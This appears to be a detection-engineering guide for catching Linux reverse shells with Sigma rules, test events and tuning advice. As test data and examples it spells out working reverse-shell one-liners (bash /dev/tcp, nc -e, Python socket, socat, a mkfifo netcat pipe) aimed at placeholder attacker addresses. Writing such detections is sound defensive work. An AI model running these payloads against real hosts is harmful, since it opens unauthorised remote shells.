# Reverse shells

> Catch bash /dev/tcp, netcat, Python and socat reverse shells, and the network events that catch the ones a command line hides.

Source: https://detection.studio/docs/deeper/reverse-shells

If a shell on a web server opens an outbound connection, the process log may give you little to go on. Use a network rule alongside the command-line rule to cover cases where the shell handles the connection itself.

> [!TIP] Page summary
> - Alert on a shell process opening an outbound connection. It catches every `/dev/tcp` trick whatever the syntax, and shells have almost no other reason to open sockets.
> - Add a process rule for the wrapped forms (`bash -c`, `nc -e`, `python -c`, `socat exec:`) built from what every variant of each payload shares.
> - Exclude container health checks that use `/dev/tcp` in a [filter file](https://detection.studio/docs/filtering) by destination instead of command line.

## Logs to collect

| Log | Written when | Setting |
| --- | --- | --- |
| [Linux process creation](https://detection.studio/docs/sources/linux-macos#linux-process-creation) | A process calls `execve` or `execveat` successfully and starts running another program | Sysmon for Linux event 1, auditd `execve` rules, or an EDR sensor |
| [Linux network connections](https://detection.studio/docs/sources/linux-macos#linux-network-connections) | A TCP connection completes in either direction, or a process's UDP traffic is seen for the first time in 30 minutes | Sysmon for Linux event 3, or an EDR sensor |

## Shell redirection leaves no process

Bash starts no process with `/dev/tcp` in its arguments when someone types a reverse shell into an interactive shell. The classic payload is `bash -i >& /dev/tcp/203.0.113.10/443 0>&1`, and `/dev/tcp` isn't a file at all. Bash itself opens the socket when it sees that path in a redirection. A web shell or a command injection bug gives an attacker one command at a time, so a shell back to a listener such as `nc -lvnp 443` is the first thing they run.

The process rule only sees the payload when something wraps it, which most exploits do. A web shell runs `sh -c "bash -c 'bash -i >& /dev/tcp/...'"`, a cron entry runs it through `/bin/sh -c`, and that wrapper's command line is what Sysmon for Linux, auditd `execve` and Elastic Defend record. The network rule further down catches the unwrapped case. Deploy the two together.

## Matching the command line

Each selection below was written against a known payload, and the test events come from an attacker who varies theirs. The rule combines the logic of three SigmaHQ rules: [Suspicious Reverse Shell Command Line](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/builtin/lnx_shell_susp_rev_shells.yml), [Potential Netcat Reverse Shell Execution](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_netcat_reverse_shell.yml) and [Python Reverse Shell Execution Via PTY And Socket Modules](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_python_reverse_shell.yml).

```sigma live exercise focus="6-25"
title: Reverse shell command line
logsource:
  product: linux
  category: process_creation
detection:
  selection_devtcp:
    CommandLine|contains: 'bash -i >& /dev/tcp/'
  selection_nc_img:
    Image|endswith:
      - '/nc'
      - '/ncat'
      - '/netcat'
  selection_nc_flag:
    CommandLine|contains:
      - ' -e '
      - ' -c '
  selection_python:
    Image|contains: 'python'
    CommandLine|contains|all:
      - ' -c '
      - 'socket'
      - 'pty'
      - 'spawn'
      - '.connect'
  condition: selection_devtcp or all of selection_nc_* or selection_python
level: high
```
```json events
[
  {"_expect": true, "_note": "A web shell runs the classic bash payload", "Image": "/usr/bin/bash", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "bash -c bash -i >& /dev/tcp/203.0.113.10/443 0>&1"},
  {"_expect": true, "_note": "The same payload without the space after >&", "Image": "/usr/bin/bash", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "bash -c bash -i >&/dev/tcp/203.0.113.10/443 0>&1"},
  {"_expect": true, "_note": "A file descriptor loop with exec, no -i at all", "Image": "/usr/bin/bash", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "bash -c exec 5<>/dev/tcp/203.0.113.10/443; cat <&5 | while read line; do $line 2>&5 >&5; done"},
  {"_expect": true, "_note": "Traditional netcat with -e", "Image": "/usr/bin/nc", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "nc -e /bin/sh 203.0.113.10 443"},
  {"_expect": true, "_note": "Python with os.dup2 and subprocess instead of pty.spawn", "Image": "/usr/bin/python3", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "python3 -c import socket,subprocess,os;s=socket.socket();s.connect(('203.0.113.10',443));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(['/bin/sh','-i'])"},
  {"_expect": true, "_note": "socat with a pty, the attacker's favourite for a full terminal", "Image": "/usr/bin/socat", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "socat exec:bash -li,pty,stderr,setsid,sigint,sane tcp:203.0.113.10:443"},
  {"_expect": false, "_note": "A Docker health check tests the database port with /dev/tcp", "Image": "/usr/bin/bash", "ParentImage": "/usr/bin/containerd-shim-runc-v2", "User": "root", "CommandLine": "bash -c </dev/tcp/db.contoso.com/5432"},
  {"_expect": false, "_note": "An administrator checks a port with netcat", "Image": "/usr/bin/nc", "ParentImage": "/usr/bin/bash", "User": "alice", "CommandLine": "nc -zv db.contoso.com 5432"},
  {"_expect": false, "_note": "socat forwards a local port, no shell", "Image": "/usr/bin/socat", "ParentImage": "/usr/lib/systemd/systemd", "User": "root", "CommandLine": "socat TCP-LISTEN:8080,fork TCP:10.20.0.15:80"}
]
```

Four of the attacker's six commands get through. Before reading on, try to rewrite `selection_devtcp` and `selection_python` around what every variant shares, add socat, and keep the three administrator events quiet.

## The fixed process rule

> [!SUCCESS]- Show the answer
> Every `/dev/tcp` shell needs the path plus a redirection that ties the socket to the shell's input, which is `0>&1`, a `<&` read, or `exec` with a file descriptor. The Docker health check has the path but none of those. It stays quiet. A health check that opens `exec 3<>/dev/tcp/` to send an HTTP request does match. Filter it by its full command line. The Python payloads all import `socket` and call `connect`, then hand the socket to a shell through `pty`, `dup2` or `subprocess`. The fixed rule requires the first two and any one of the last three. socat only becomes a shell when it runs `exec:` or `system:`.

```sigma live focus="7-57"
title: Reverse shell command line
id: 4e9a2c71-5b8d-4f36-a0c2-7d1e3b6f9a52
logsource:
  product: linux
  category: process_creation
detection:
  selection_devtcp_path:
    CommandLine|contains:
      - '/dev/tcp/'
      - '/dev/udp/'
  selection_devtcp_io:
    CommandLine|contains:
      - '0>&1'
      - '<&'
      - 'exec '
  selection_nc_img:
    Image|endswith:
      - '/nc'
      - '/ncat'
      - '/netcat'
      - '/nc.traditional'
  selection_nc_flag:
    CommandLine|contains:
      - ' -e '
      - ' -c '
  selection_python_img:
    Image|contains: 'python'
  selection_python_socket:
    CommandLine|contains|all:
      - 'socket'
      - 'connect'
  selection_python_shell:
    CommandLine|contains:
      - 'pty'
      - 'dup2'
      - 'subprocess'
  selection_socat_img:
    Image|endswith: '/socat'
  selection_socat_exec:
    CommandLine|contains:
      - 'exec:'
      - 'system:'
  selection_interactive_img:
    Image|endswith:
      - '/sh'
      - '/bash'
      - '/dash'
  selection_interactive_flag:
    - CommandLine|endswith: ' -i'
    - CommandLine|contains: ' -i '
  selection_interactive_parent:
    - ParentImage|endswith:
        - '/perl'
        - '/nc'
        - '/ncat'
        - '/socat'
    - ParentImage|contains:
        - '/python'
        - '/php'
  condition: all of selection_devtcp_* or all of selection_nc_* or all of selection_python_* or all of selection_socat_* or all of selection_interactive_*
level: high
```
```json events
[
  {"_expect": true, "_note": "A web shell runs the classic bash payload", "Image": "/usr/bin/bash", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "bash -c bash -i >& /dev/tcp/203.0.113.10/443 0>&1"},
  {"_expect": true, "_note": "The same payload without the space after >&", "Image": "/usr/bin/bash", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "bash -c bash -i >&/dev/tcp/203.0.113.10/443 0>&1"},
  {"_expect": true, "_note": "A file descriptor loop with exec, no -i at all", "Image": "/usr/bin/bash", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "bash -c exec 5<>/dev/tcp/203.0.113.10/443; cat <&5 | while read line; do $line 2>&5 >&5; done"},
  {"_expect": true, "_note": "Traditional netcat with -e", "Image": "/usr/bin/nc", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "nc -e /bin/sh 203.0.113.10 443"},
  {"_expect": true, "_note": "Python with os.dup2 and subprocess instead of pty.spawn", "Image": "/usr/bin/python3", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "python3 -c import socket,subprocess,os;s=socket.socket();s.connect(('203.0.113.10',443));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(['/bin/sh','-i'])"},
  {"_expect": true, "_note": "socat with a pty, the attacker's favourite for a full terminal", "Image": "/usr/bin/socat", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "socat exec:bash -li,pty,stderr,setsid,sigint,sane tcp:203.0.113.10:443"},
  {"_expect": true, "_note": "A Perl script forks and starts an interactive shell on its socket", "Image": "/bin/sh", "ParentImage": "/usr/bin/perl", "User": "www-data", "CommandLine": "/bin/sh -i"},
  {"_expect": true, "_note": "socat runs bash -i, seen from the child's side", "Image": "/usr/bin/bash", "ParentImage": "/usr/bin/socat", "User": "www-data", "CommandLine": "bash -i"},
  {"_expect": false, "_note": "An administrator starts an interactive shell over SSH", "Image": "/usr/bin/bash", "ParentImage": "/usr/sbin/sshd", "User": "alice", "CommandLine": "bash -i"},
  {"_expect": false, "_note": "A Docker health check tests the database port with /dev/tcp", "Image": "/usr/bin/bash", "ParentImage": "/usr/bin/containerd-shim-runc-v2", "User": "root", "CommandLine": "bash -c </dev/tcp/db.contoso.com/5432"},
  {"_expect": false, "_note": "An administrator checks a port with netcat", "Image": "/usr/bin/nc", "ParentImage": "/usr/bin/bash", "User": "alice", "CommandLine": "nc -zv db.contoso.com 5432"},
  {"_expect": false, "_note": "socat forwards a local port, no shell", "Image": "/usr/bin/socat", "ParentImage": "/usr/lib/systemd/systemd", "User": "root", "CommandLine": "socat TCP-LISTEN:8080,fork TCP:10.20.0.15:80"}
]
```

The `selection_interactive` group matches the shell process instead of the payload. The attacker can obfuscate the payload text any way they like. PHP and Python payloads open the socket in the interpreter and then start `sh -i` or `bash -i` with the socket as its input. The child is still an interactive shell, and its parent is an interpreter or a network tool. A Perl one-liner that ends in `exec` escapes this group unless it forks first. The shell replaces the Perl process and keeps Perl's parent. A web server's PHP process has no reason to start an interactive shell, and neither has `socat` outside a few admin scripts.

The OpenBSD netcat that Ubuntu ships has no `-e`, so attackers on Ubuntu pipe a named pipe through it instead:

```bash
mkfifo /tmp/f; nc 203.0.113.10 443 < /tmp/f | sh > /tmp/f
```

Neither rule on this page sees that one, because `nc` holds the socket and has no suspicious flag. Pair them with SigmaHQ's [Named Pipe Created Via Mkfifo](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_mkfifo_named_pipe_creation.yml).

> [!TIP] Run it in the lab
> [The reverse shell test in the lab](https://detection.studio/?lab=reverse-shell) runs four commands in a Linux guest in your browser and grades this rule on the process events built from auditd's `EXECVE` records. Its third step repeats the redirection inside a script, where the running shell opens the socket and you get no command line to match.

## Shells that open sockets

Alerting on the connection a shell opens needs no knowledge of the payload. Typed redirections, encoded payloads and future variants all match. SigmaHQ's [Linux Reverse Shell Indicator](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/network_connection/net_connection_lnx_back_connect_shell_dev.yml) does this for bash and any connection that isn't to localhost. The rule below adds `ksh`, since ksh93 supports `/dev/tcp` as well, and `zsh`, whose `ztcp` module opens sockets. `dash`, the `/bin/sh` on Debian and Ubuntu, has no `/dev/tcp`. It can stay out.

```sigma live focus="7-15"
title: Shell opened a network connection
id: 7b3d5f08-1c6e-4a92-8e47-0d2c9f5a3b16
logsource:
  product: linux
  category: network_connection
detection:
  selection:
    Image|endswith:
      - '/bash'
      - '/ksh'
      - '/zsh'
  filter_main_local:
    DestinationIp:
      - '127.0.0.1'
      - '::1'
  condition: selection and not filter_main_local
level: high
```
```json events
[
  {"_expect": true, "_note": "bash connects back to the attacker's listener", "Image": "/usr/bin/bash", "User": "www-data", "DestinationIp": "203.0.113.10", "DestinationPort": 443, "Computer": "web01.contoso.com"},
  {"_expect": true, "_note": "A payload typed into an existing shell, so no process recorded it", "Image": "/usr/bin/bash", "User": "www-data", "DestinationIp": "203.0.113.10", "DestinationPort": 53, "Computer": "web01.contoso.com"},
  {"_expect": false, "_note": "A health check opens the database port from inside a container", "Image": "/usr/bin/bash", "User": "root", "DestinationIp": "10.20.0.15", "DestinationPort": 5432, "Computer": "app03.contoso.com"},
  {"_expect": false, "_note": "curl downloads a package index", "Image": "/usr/bin/curl", "User": "root", "DestinationIp": "198.51.100.40", "DestinationPort": 443, "Computer": "web01.contoso.com"},
  {"_expect": true, "_note": "An attacker shell connects to the same database host on another port", "Image": "/usr/bin/bash", "User": "www-data", "DestinationIp": "10.20.0.15", "DestinationPort": 4444, "Computer": "app03.contoso.com"}
]
```
```yaml filter focus="8-11"
title: Database port health checks
logsource:
  product: linux
  category: network_connection
filter:
  rules:
    - 7b3d5f08-1c6e-4a92-8e47-0d2c9f5a3b16 # Shell opened a network connection
  selection:
    Image: '/usr/bin/bash'
    DestinationIp: '10.20.0.15'
    DestinationPort: 5432
  condition: not selection
```

The filter names one destination and one port. An attacker who gets into the same container and calls home still alerts. A command-line filter can't work here. In Sysmon for Linux, a network event carries no command line. Filtering on the process name alone would hide every bash reverse shell on the host.

## Severity and tuning

The process and network rules belong at high, with the network rule paging from internet-facing hosts. A shell on a web server has no innocent reason to talk to an address outside the organisation's own ranges. Developer workstations are the exception. People there use `/dev/tcp` for quick port checks. Scope the network rule to servers with a host group in the [filter file](https://detection.studio/docs/filtering) rather than lowering its level.

## Hunting tips

Upgrading a raw shell to a TTY starts a new process even when the payload was typed into an existing shell. It's the first thing most operators do, so `su`, `sudo` and editors work, and it gives you a process event for the case the command-line rule misses. The usual commands are `python3 -c 'import pty; pty.spawn("/bin/sh")'` and `/usr/bin/script -qc /bin/bash /dev/null`, followed by `stty raw -echo` on their side. SigmaHQ's Python Spawning Pretty TTY rule catches the Python form, and Interactive Bash Suspicious Children catches it under `bash -i`.

Relay tools such as GSocket hide the attacker's address. Both `gs-netcat` and the operator both connect outbound to the public Global Socket relay network. Microsoft's November 2026 write-up describes web server intrusions that use it. In Microsoft's words, there is "no threat actor-owned IP address or domain to block". The shell's parent is `gs-netcat`, which holds the relay connection, so expect the network rule above to stay quiet. Hunt for `gs-netcat` process names (Microsoft also saw it run as `systemd-remount-d`), staging under `/dev/shm/.gs-`, and connections to `gsocket.io`. Add `/gs-netcat` to `selection_interactive_parent` once you know the binary names on your hosts.

## Prevention and testing

An outbound allowlist on your servers leaves a reverse shell with nowhere to connect. Most servers have a short list of addresses they need to reach. Allow those and drop the rest.

- [Network egress](https://detection.studio/docs/deeper/egress): The system tools that still reach out.

To test, send a shell to an address with no host behind it. `timeout` ends it after three seconds.

```bash
timeout 3 bash -c 'bash -i >& /dev/tcp/192.0.2.10/4444 0>&1'
```

The process rule should alert on the `/dev/tcp/` command line. The network rule alerts too if your sensor records attempts as well as completed connections.

## Recordings in Labs

| Atomic Red Team test | Rules matched |
| --- | --- |
| [Python pty module and spawn function used to spawn sh or bash](https://detection.studio/labs/replay?test=T1059.006-4) | 1, up to medium |

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [Interactive Bash Suspicious Children](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_susp_interactive_bash.yml) | SigmaHQ/sigma | Children of `bash -i` such as `pty.spawn`, `whoami` and netcat, the session after the shell connects |
| [Python Spawning Pretty TTY Via PTY Module](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_python_pty_spawn.yml) | SigmaHQ/sigma | The Python TTY upgrade, with or without a socket in the same command |
| [Potential Perl Reverse Shell Execution](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_perl_reverse_shell.yml) | SigmaHQ/sigma | `perl -e` one-liners with `Socket`, `connect` and `exec` |
| [Potential PHP Reverse Shell](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_php_reverse_shell.yml) | SigmaHQ/sigma | `php -r` with `fsockopen` and a shell name |
| [Potential Ruby Reverse Shell](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_ruby_reverse_shell.yml) | SigmaHQ/sigma | `ruby -e` with `TCPSocket` and a shell name |
| [Suspicious Use of /dev/tcp](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/builtin/lnx_susp_dev_tcp.yml) | SigmaHQ/sigma | Keyword search for ten fixed `/dev/tcp` payloads in any Linux log, shell history included |
| [Linux LOLBin - Netcat Reverse Shell Flags](https://github.com/dcrowder252/threat-hunting-detections/blob/main/linux/lolbins-curl-wget-python-netcat/linux_lolbin_netcat_reverse_shell_flags.yml) | dcrowder252/threat-hunting-detections | Experimental. Adds the `--exec` long form to the `-e` check |

## References

- [SigmaHQ: Suspicious Reverse Shell Command Line](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/builtin/lnx_shell_susp_rev_shells.yml)
- [SigmaHQ: Potential Netcat Reverse Shell Execution](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_netcat_reverse_shell.yml)
- [SigmaHQ: Python Reverse Shell Execution Via PTY And Socket Modules](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_python_reverse_shell.yml)
- [SigmaHQ: Linux Reverse Shell Indicator](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/network_connection/net_connection_lnx_back_connect_shell_dev.yml)
- [SigmaHQ: Named Pipe Created Via Mkfifo](https://github.com/SigmaHQ/sigma/blob/master/rules/linux/process_creation/proc_creation_lnx_mkfifo_named_pipe_creation.yml)
- [GNU Bash manual: Redirections](https://www.gnu.org/software/bash/manual/html_node/Redirections.html)
- [ATT&CK T1059.004: Unix Shell](https://attack.mitre.org/techniques/T1059/004/)
- [Microsoft: How threat actors are weaponizing GSocket for stealthy C2](https://www.microsoft.com/en-us/security/blog/2026/11/11/global-socket-how-threat-actors-weaponizing-gsocket-stealthy-c2/)
- [InternalAllTheThings: Reverse shell cheat sheet](https://github.com/swisskyrepo/InternalAllTheThings/blob/main/docs/cheatsheets/shell-reverse-cheatsheet.md)
- [Sysdig: Hunting reverse shells, how the Sysdig Threat Research Team builds smarter detection rules](https://www.sysdig.com/blog/hunting-reverse-shells-how-the-sysdig-threat-research-team-builds-smarter-detection-rules)
